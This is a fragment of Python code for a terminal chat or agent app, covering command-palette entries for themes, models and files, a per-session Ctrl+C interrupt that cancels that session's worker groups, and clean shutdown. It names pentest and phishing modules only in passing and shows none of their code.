        for name in theme_choices():
            entries.append(PaletteEntry(
                key=f"theme:{name}", title=f"theme {name}", group="theme",
                run=(lambda n=name: self._cmd_theme([n])),
            ))

        # Models, capped: the catalog can be long and the palette is a shortcut,
        # not a replacement for /model.
        try:
            models = sources_mod.models_for(self.cfg.base_url) or tuple(KNOWN_MODELS)
        except Exception:
            models = tuple(KNOWN_MODELS)
        for name in models[:24]:
            pin, pout = price_for(name)
            entries.append(PaletteEntry(
                key=f"model:{name}", title=name,
                hint=f"${pin:.2f}/${pout:.2f} per Mtok", group="model",
                run=(lambda n=name: self._cmd_model([n])),
            ))

        # Files, so the palette can also be a "jump to" — the action inserts the
        # @mention into the prompt rather than submitting it.
        try:
            for path in _iter_files(self.cfg.workdir, limit=120)[:120]:
                entries.append(PaletteEntry(
                    key=f"file:{path}", title=path, group="file",
                    run=(lambda pth=path: self._mention_file(pth)),
                ))
        except Exception:
            pass

        return entries

    def _mention_file(self, path: str) -> None:
        """Drop an @mention into the prompt, cursor at the end."""
        inp = self.query_one("#input", Input)
        inp.value = f"@{path} "
        inp.cursor_position = len(inp.value)
        inp.focus()

    def _palette_done(self, entry: PaletteEntry | None) -> None:
        if entry is None or entry.run is None:
            self.query_one("#input", Input).focus()
            return
        # The screen is gone by the time this runs; run the action directly.
        entry.run()
        self.query_one("#input", Input).focus()

    # ---- key actions ------------------------------------------------------
    def action_interrupt(self) -> None:
        """Ctrl+C — stop the work in the session on screen.

        Only that session. A campaign in another session is a separate
        engagement the operator did not ask to stop, and cancelling every
        worker would kill it as a side effect of interrupting a chat. The
        session's own worker group is what gets cancelled, which is exactly the
        set of workers that session spawned.
        """
        session = self.book.shown()
        if not session.busy:
            others = [s for s in self.book if s.busy and s.uid != session.uid]
            if others:
                names = ", ".join(s.label for s in others)
                self._sys_line(
                    f"nothing to interrupt here — {names} is still running "
                    f"(/sessions to switch)", warn=True)
            else:
                self._sys_line("nothing to interrupt")
            return
        session.cancelled = True
        # If a permission modal is open, dismiss it so the turn can unwind
        # instead of hanging on an unanswered future.
        if isinstance(self.screen, PermissionModal):
            self.query_one("#input", Input).disabled = False
            self.screen.dismiss("no")
        # Stop this session's workers promptly. `cancel_group` rather than
        # `cancel_all`: the group is suffixed with the session's uid, so this
        # reaches the turn, the campaign and the long commands that session
        # started and nothing else. The bare group name is cancelled too, for
        # the workers that are not session-scoped (the pentest pump, the RCE
        # operator) — those belong to the app, and leaving them running would
        # keep a cancelled session's browser ticking.
        try:
            self.workers.cancel_group(self, session.group)
            for group in ("default", "pentest-pump", "pentest-operator",
                          "pentest-open", "see", "connect", "clip"):
                self.workers.cancel_group(self, f"{group}-s{session.uid}")
        except Exception:
            pass
        self._sys_line("interrupt requested…", warn=True)

    def action_clear(self) -> None:
        self._cmd_clear()

    def action_quit(self) -> None:
        try:
            phish_mod.stop()
        except Exception:
            pass
        try:
            self._voice.shutdown()
        except Exception:
            pass
        try:
            self._discord.stop()
        except Exception:
            pass
        self.exit()
